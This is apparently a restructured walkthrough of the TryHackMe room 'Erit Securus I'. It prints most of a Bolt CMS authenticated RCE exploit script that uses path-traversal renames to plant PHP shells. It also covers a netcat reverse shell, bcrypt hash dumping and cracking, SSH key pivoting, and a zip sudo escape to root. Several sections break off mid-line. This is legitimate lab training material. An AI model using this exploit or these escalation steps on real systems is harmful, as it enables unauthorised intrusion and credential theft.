# Erit Securus I

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-22D8A1BA7495BB1E`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Erit Securus I.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Erit%20Securus%20I.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

How many ports are open? 2* What ports are open? Comma separated, lowest first: , 22,80*

## Concept

How many ports are open? 2* What ports are open? Comma separated, lowest first: , 22,80*

## Objective

Reproduce the documented solution for Erit Securus I and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Reconnaissance
- Exploit
- Reverse shell
- Priv esc

## Tools

nmap, wget, netcat, python, file, john, radare2, git

## Phases

### recon: Reconnaissance

How many ports are open? 2* What ports are open? Comma separated, lowest first: , 22,80*

**Expected:** ┌──(kali㉿kali)-[~]
└─$ sudo nmap -sC -sV -T4 -A -Pn -sS -n {target_ip}
[sudo] password for kali: 
Starting Nmap 7.92 ( https://nmap.org ) at 2022-10-09 12:59 EDT
Nmap scan report for {target_ip}
Host is up (0.21s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 6.7p1 Debian 5+deb8u8 (protocol 2.0)
| ssh-hostkey: 
|   1024 b1:ac:a9:92:d3:2a:69:91:68:b4:6a:ac:45:43:fb:ed (DSA)
|   2048 3a:3f:9f:59:29:c8:20:d7:3a:c5:04:aa:82:36:68:3f (RSA)
|   256 f9:2f:bb:e3:ab:95:ee:9e:78:7c:91:18:7d:95:84:ab (ECDSA)
|_  256 49:0e:6f:cb:ec:6c:a5:97:67:cc:3c:31:ad:94:a4:54 (ED25519)
80/tcp open  http    nginx 1.6.2
|_http-server-header: nginx/1.6.2
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).
TCP/IP fingerprint:
OS:SCAN(V=7.92%E=4%D=10/9%OT=22%CT=1%CU=30142%PV=Y%DS=2%DC=T%G=Y%TM=6342FE2
OS:9%P=x86_64-pc-linux-gnu)SEQ(SP=104%GCD=2%ISR=109%TI=Z%CI=I%II=I%TS=8)SEQ
OS:(TS=8)SEQ(CI=I%TS=8)OPS(O1

### exploitation: Exploit

Download exploit for this app. The exploit works, but might not fire every time. If you first don't succeed... https://github.com/jesusgavancho/Boltcms-Auth-rce-py In the exploit from 2020-04-05, what language is used to write the exploit? python* As the exploit is authenticated, you will also need a username and password. Knowing the URI for the login-portal is also critical for the exploit to work. Find the login-portal and try login in. admin:password*

```text
┌──(kali㉿kali)-[~/bolt]
└─$ git clone https://github.com/r3m0t3nu11/Boltcms-Auth-rce-py.git                   
Cloning into 'Boltcms-Auth-rce-py'...
remote: Enumerating objects: 30, done.
remote: Counting objects: 100% (30/30), done.
remote: Compressing objects: 100% (27/27), done.
remote: Total 30 (delta 3), reused 3 (delta 0), pack-reused 0
Receiving objects: 100% (30/30), 8.23 KiB | 936.00 KiB/s, done.
Resolving deltas: 100% (3/3), done.
                                                                                                             
┌──(kali㉿kali)-[~/bolt]
└─$ ls
Boltcms-Auth-rce-py
                                                                                                             
┌──(kali㉿kali)-[~/bolt]
└─$ cd Boltcms-Auth-rce-py 
                                                                                                             
┌──(kali㉿kali)-[~/bolt/Boltcms-Auth-rce-py]
└─$ ls
exploit.py  README.md  requirements.txt
                                                                                                             
┌──(kali㉿kali)-[~/bolt/Boltcms-Auth-rce-py]
└─$ cat exploit.py        
#!/usr/bin/python

import requests
import sys
import warnings
import re
import os
from bs4 import BeautifulSoup
from colorama import init 
from termcolor import colored 
  
init() 
#pip install -r requirements.txt
print(colored('''
 ▄▄▄▄▄▄▄▄▄▄   ▄▄▄▄▄▄▄▄▄▄▄  ▄       ▄▄▄▄▄▄▄▄▄▄▄  ▄▄▄▄▄▄▄▄▄▄▄  ▄▄       ▄▄  ▄▄▄▄▄▄▄▄▄▄▄      
▐░░░░░░░░░░▌ ▐░░░░░░░░░░░▌▐░▌     ▐░░░░░░░░░░░▌▐░░░░░░░░░░░▌▐░░▌     ▐░░▌▐░░░░░░░░░░░▌     
▐░█▀▀▀▀▀▀▀█░▌▐░█▀▀▀▀▀▀▀█░▌▐░▌      ▀▀▀▀█░█▀▀▀▀ ▐░█▀▀▀▀▀▀▀▀▀ ▐░▌░▌   ▐░▐░▌▐░█▀▀▀▀▀▀▀▀▀      
▐░▌       ▐░▌▐░▌       ▐░▌▐░▌          ▐░▌     ▐░▌          ▐░▌▐░▌ ▐░▌▐░▌▐░▌               
▐░█▄▄▄▄▄▄▄█░▌▐░▌       ▐░▌▐░▌          ▐░▌     ▐░▌          ▐░▌ ▐░▐░▌ ▐░▌▐░█▄▄▄▄▄▄▄▄▄      
▐░░░░░░░░░░▌ ▐░▌       ▐░▌▐░▌          ▐░▌     ▐░▌          ▐░▌  ▐░▌  ▐░▌▐░░░░░░░░░░░▌     
▐░█▀▀▀▀▀▀▀█░▌▐░▌       ▐░▌▐░▌          ▐░▌     ▐░▌          ▐░▌   ▀   ▐░▌ ▀▀▀▀▀▀▀▀▀█░▌ 
▐░▌       ▐░▌▐░▌       ▐░▌▐░▌          ▐░▌     ▐░▌          ▐░▌       ▐░▌          ▐░ 
▐░█▄▄▄▄▄▄▄█░▌▐░█▄▄▄▄▄▄▄█░▌▐░█▄▄▄▄▄▄▄▄▄ ▐░▌     ▐░█▄▄▄▄▄▄▄▄▄ ▐░▌       ▐░▌ ▄▄▄▄▄▄▄▄▄█░▌
▐░░░░░░░░░░▌ ▐░░░░░░░░░░░▌▐░░░░░░░░░░░▌▐░▌     ▐░░░░░░░░░░░▌▐░▌       ▐░▌▐░░░░░░░░░░░▌
 ▀▀▀▀▀▀▀▀▀▀   ▀▀▀▀▀▀▀▀▀▀▀  ▀▀▀▀▀▀▀▀▀▀▀  ▀       ▀▀▀▀▀▀▀▀▀▀▀  ▀         ▀  ▀▀▀▀▀▀▀▀▀▀▀

Pre Auth rce with low credintanl
#Zero-way By @r3m0t3nu11 speical thanks to @dracula @Mr_Hex''',"blue"))

if len(sys.argv) != 4:
    print((len(sys.argv)))
    print((colored("[~] Usage : ./bolt.py url username password","red")))
    exit()
url = sys.argv[1]
username = sys.argv[2]
password = <REDACTED_SECRET>

request = requests.session()
print((colored("[+] Retrieving CSRF token to submit the login form","green")))
page = request.get(url+"/bolt/login")
html_content = page.text
soup = BeautifulSoup(html_content, 'html.parser')
token = <REDACTED_SECRET>'input')[2].get("value")

login_info = {
    "user_login[username]": username,
    "user_login[password]": password,
    "user_login[login]": "",
     "user_login[_token]": token
   }

login_request = request.post(url+"/bolt/login", login_info)
print((colored("[+] Login token is : {0}","green")).format(token))

aaa = request.get(url+"/bolt/profile")
soup0 = BeautifulSoup(aaa.content, 'html.parser')
token0 = soup0.findAll('input')[6].get("value")
data_profile = { 
        "user_profile[password][first]":"password",
        "user_profile[password][second]":"password",
        "user_profile[email]":"a@a.com",
        "user_profile[displayname]":"",
        "user_profile[save]":"",
        "user_profile[_token]":token0

                }
profile = request.post(url+'/bolt/profile',data_profile)

cache_csrf = request.get(url+"/bolt/overview/showcases")

soup1 = BeautifulSoup(cache_csrf.text, 'html.parser')
csrf = soup1.findAll('div')[12].get("data-bolt_csrf_token")

asyncc = request.get(url+"/async/browse/cache/.sessions?multiselect=true")
soup2 = BeautifulSoup(asyncc.text, 'html.parser')
tables = soup2.find_all('span', class_ = 'entry disabled')

print((colored("[+] SESSION INJECTION ","green")))
for all_tables in tables: 

        f= open("session.txt","a+")
        f.write(all_tables.text+"\n")
        f.close()
        num_lines = sum(1 for line in open('session.txt'))

        renamePostData = {
                "namespace": "root",
                "parent": "/app/cache/.sessions",
                "oldname": all_tables.text,
                "newname": "../../../public/files/test{}.php".format(num_lines),
                "token": csrf
           }
        rename = request.post(url+"/async/folder/rename", renamePostData)

        try:
                url1 = url+'/files/test{}.php?test=ls%20-la'.format(num_lines)

                rev = requests.get(url1).text
                r1 = re.findall('php',rev)

                r2 = r1[0]
                if r2 == "php" : 
                        fileINJ = "test{}".for
```

### exploitation: Reverse shell

We can create a simple php-shell on the server, like this:echo ''>c.phpThis we can use to upload a netcat reverse shell on the system and get a reverse shell, as there is no netcat on the box. If you are using Kali Linux, the netcat installed supports the -e parameter (execute). Using this parameter we can start a shell upon connecting. The e parameter is often removed from netcat in a lot of the Linux distributions, because it can be exploited to gain a shell. :-) First we link the installed ne

Documented artifact:
Now we have access, we can create a simple PHP shell on the server:

Enter OS command , for exit 'quit' : echo ''>cmd.php    
";s:8:"*stack";a:0:{}s:10:"*enabled";i:1;s:17:"*shadowpassword";N;s:14:"*shadowtoken";N;s:17:"*shadowvalidity";N;s:15:"*failedlogins";i:0;s:17:"*throttleduntil";N;s:8:"*roles";a:2:{i:0;s:4:"root";i:1;s:8:"everyone";}s:7:"_fields";a:0:{}s:42:"Bolt\Storage\Entity\Entity_specialFields";a:2:{i:0;s:3:"app";i:1;s:6:"values";}s:7:"*_app";N;s:12:"*_internal";a:1:{i:0;s:11:"contenttype";}}s:8:"*token";O:29:"Bolt\Storage\Entity\Authtoken":12:{s:5:"*id";s:1:"3";s:10:"*user_id";i:1;s:8:"*token";s:64:"34e3f69a6fc2261d519381fba1f6b235abc31e4c27f7df4e2559812eaadd53fc";s:7:"*salt";s:32:"d34f9accf4805f6d1eb98f5d698722af";s:11:"*lastseen";O:13:"Carbon\Carbon":3:{s:4:"date";s:26:"2020-04-25 12:32:10.117842";s:13:"timezone_type";i:3;s:8:"timezone";s:3:"UTC";}s:5:"*ip";s:10:"{target_ip}";s:12:"*useragent";s:22:"python-requests/2.23.0";s:11:"*validity";O:13:"Ca

**Expected:** ┌──(kali㉿kali)-[~/bolt/Boltcms-Auth-rce-py]
└─$ python3 exploit.py http://erit.thm admin password

 ▄▄▄▄▄▄▄▄▄▄   ▄▄▄▄▄▄▄▄▄▄▄  ▄       ▄▄▄▄▄▄▄▄▄▄▄  ▄▄▄▄▄▄▄▄▄▄▄  ▄▄       ▄▄  ▄▄▄▄▄▄▄▄▄▄▄                        
▐░░░░░░░░░░▌ ▐░░░░░░░░░░░▌▐░▌     ▐░░░░░░░░░░░▌▐░░░░░░░░░░░▌▐░░▌     ▐░░▌▐░░░░░░░░░░░▌                       
▐░█▀▀▀▀▀▀▀█░▌▐░█▀▀▀▀▀▀▀█░▌▐░▌      ▀▀▀▀█░█▀▀▀▀ ▐░█▀▀▀▀▀▀▀▀▀ ▐░▌░▌   ▐░▐░▌▐░█▀▀▀▀▀▀▀▀▀                        
▐░▌       ▐░▌▐░▌       ▐░▌▐░▌          ▐░▌     ▐░▌          ▐░▌▐░▌ ▐░▌▐░▌▐░▌                                 
▐░█▄▄▄▄▄▄▄█░▌▐░▌       ▐░▌▐░▌          ▐░▌     ▐░▌          ▐░▌ ▐░▐░▌ ▐░▌▐░█▄▄▄▄▄▄▄▄▄                        
▐░░░░░░░░░░▌ ▐░▌       ▐░▌▐░▌          ▐░▌     ▐░▌          ▐░▌  ▐░▌  ▐░▌▐░░░░░░░░░░░▌                       
▐░█▀▀▀▀▀▀▀█░▌▐░▌       ▐░▌▐░▌          ▐░▌     ▐░▌          ▐░▌   ▀   ▐░▌ ▀▀▀▀▀▀▀▀▀█░▌                       
▐░▌       ▐░▌▐░▌       ▐░▌▐░▌          ▐░▌     ▐░▌          ▐░▌       ▐░▌          ▐░                        
▐░█▄▄▄▄▄▄▄█░▌▐░█▄▄▄▄▄

### analysis: Priv esc

In the app/database directory you will find the bolt.db SQLite3 database file bolt.db bolt.db: SQLite 3.x database, last written using SQLite version 3020001 Open database: This contains a lot of tables: We list the bolt user database, like this: We see two users, the admin we already own, the other one is a wild one. We also see another IP address, {target_ip} (note to self) We copy the hash and save it to a file. Then run it through john the ripper, using the infamous "rockyou wordlist john

Documented artifact:
www-data@Erit:/var/www/html/public/files$ cd ../../app/database
cd ../../app/database
www-data@Erit:/var/www/html/app/database$ ls
ls
bolt.db
www-data@Erit:/var/www/html/app/database$ sqlite3 bolt.db
sqlite3 bolt.db
.tables
bolt_authtoken          bolt_field_value        bolt_pages            
bolt_blocks             bolt_homepage           bolt_relations        
bolt_content_changelog  bolt_log                bolt_showcases        
bolt_cron               bolt_log_change         bolt_taxonomy         
bolt_entries            bolt_log_system         bolt_users            
select * from bolt_users
;
1|admin|$2y$10$id08BrqKsH9TtviCH4Q9q.W6nF38j2RpODkGajLmg77cMCWBNFMYG||0|a@a.com|2022-10-09 18:29:06|{target_ip}|[]|1|||||["root","everyone"]
2|wildone|$2y$10$ZZqbTKKlgDnCMvGD2M0SxeTS3GPSCljXWtd172lI2zj3p6bjOCGq.|Wile E Coyote|0|wild@one.com|2020-04-25 16:03:44|{target_ip}|[]|1|||||["editor"]

┌──(kali㉿kali)-[~/bolt/Boltcms-Auth-rce-py]
└─$ echo '$2y$10$ZZqbTKKlgDnCMvGD2M0

**Expected:** We see two users, the admin we already own, the other one is a wild one.

### lateral_movement: Pivoting

User wileec has a ssh private-key! wileec@Erit:~$ ls -lart .ssh/ rw-r--r-- 1 wileec wileec 393 Apr 25 15:19 id_rsa.pub rw------- 1 wileec wileec 1675 Apr 25 15:19 id_rsa rw-r--r-- 1 wileec wileec 222 Apr 25 15:32 known_hosts Remember the other IP address? We could try to connect to that one, using the SSH key: ssh wileec@{target_ip} Remember: This has to be done from inside of the box, as this network is not available to you from the outside. We can sudo! If you look at gtfobins we can see how

**Expected:** wileec@Erit:~$ ls -la .ssh    ls -la .ssh
ls -la .ssh
total 20
drwxr-xr-x 2 wileec wileec 4096 Apr 25  2020 .
drwxr-xr-x 4 wileec wileec 4096 Apr 25  2020 ..
-rw------- 1 wileec wileec 1675 Apr 25  2020 id_rsa
-rw-r--r-- 1 wileec wileec  393 Apr 25  2020 id_rsa.pub
-rw-r--r-- 1 wileec wileec  222 Apr 25  2020 known_hosts

Remember the other IP address? We could try to connect to that one, using the SSH key: 

wileec@Erit:~$ ssh wileec@192.ssh wileec@{target_ip}
ssh wileec@{target_ip}

The programs included with the Debian GNU/Linux system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
permitted by applicable law.
Last login: Sat Apr 25 12:36:02 2020 from {target_ip}
$ SHELL=/bin/bash script -q /dev/null
SHELL=/bin/bash script -q /dev/null
wileec@Securus:~$ sudo -l           sudo -l
sudo -l
Matching Defaults entries for wileec

### privilege_escalation: Privesc #2

Using the sudo-trick, we’re now mr or mrs Smith (and admit, who does not want to be a Mr. or Mrs. Smith once in their life?), as an extra reward, there is flag 2 here. Flag 2 <REDACTED_FLAG>*

**Expected:** wileec@Securus:~$ TF=$(mktemp -u)   TF=$(mktemp -u)
TF=$(mktemp -u)
wileec@Securus:~$ sudo -u jsmith zipsudo -u jsmith zip $TF /etc/hosts -T -TT 'sh #'
sudo -u jsmith zip $TF /etc/hosts -T -TT 'sh #'
  adding: etc/hosts (deflated 32%)
$ sudo rm $TF
sudo rm $TF
rm: missing operand
Try 'rm --help' for more information.
$ SHELL=/bin/bash script -q /dev/null
SHELL=/bin/bash script -q /dev/null

jsmith@Securus:/home/wileec$ cd ..                        cd ..
cd ..
jsmith@Securus:/home$ ls                    ls
ls
jsmith  wileec
jsmith@Securus:/home$ cd jsmith             cd jsmith
cd jsmith
jsmith@Securus:~$ ls -la            ls -la
ls -la
total 24
drwxrwx--- 2 jsmith jsmith 4096 Apr 25  2020 .
drwxr-xr-x 4 root   root   4096 Apr 26  2020 ..
-rw-r--r-- 1 jsmith jsmith  220 Nov  5  2016 .bash_logout
-rw-r--r-- 1 jsmith jsmith 3515 Nov  5  2016 .bashrc
-rw-r--r-- 1 jsmith jsmith   33 Apr 25  2020 flag2.txt
-rw-r--r-- 1 jsmith jsmith  675 Nov  5  2016 .profile
jsmith@Securus:~$ cat flag2.txt

### analysis: Root

As jsmith, we again check for sudo rights (this btw, should be your first action on any box when gaining access to a account) There are several ways to exploit this rights. Go for it! What sudo rights does jsmith have? (ALL : ALL) NOPASSWD: ALL* Flag 3 <REDACTED_FLAG>* [[PowerShell for Pentesters]]

**Expected:** jsmith@Securus:~$ sudo -l           sudo -l
sudo -l
Matching Defaults entries for jsmith on Securus:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User jsmith may run the following commands on Securus:
    (ALL : ALL) NOPASSWD: ALL
jsmith@Securus:~$ sudo su           sudo su
sudo su
root@Securus:/home/jsmith# ls -la
ls -la
total 24
drwxrwx--- 2 jsmith jsmith 4096 Apr 25  2020 .
drwxr-xr-x 4 root   root   4096 Apr 26  2020 ..
-rw-r--r-- 1 jsmith jsmith  220 Nov  5  2016 .bash_logout
-rw-r--r-- 1 jsmith jsmith 3515 Nov  5  2016 .bashrc
-rw-r--r-- 1 jsmith jsmith   33 Apr 25  2020 flag2.txt
-rw-r--r-- 1 jsmith jsmith  675 Nov  5  2016 .profile
root@Securus:/home/jsmith# cd /root
cd /root
root@Securus:~# ls -la
ls -la
total 28
drwx------  4 root root 4096 Apr 26  2020 .
drwxr-xr-x 22 root root 4096 Apr 17  2020 ..
lrwxrwxrwx  1 root root    9 Apr 22  2020 .bash_history -> /dev/null
-rw-r--r--  1 root root  570 Jan 31  2010 .

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Erit Securus I.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Erit%20Securus%20I.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
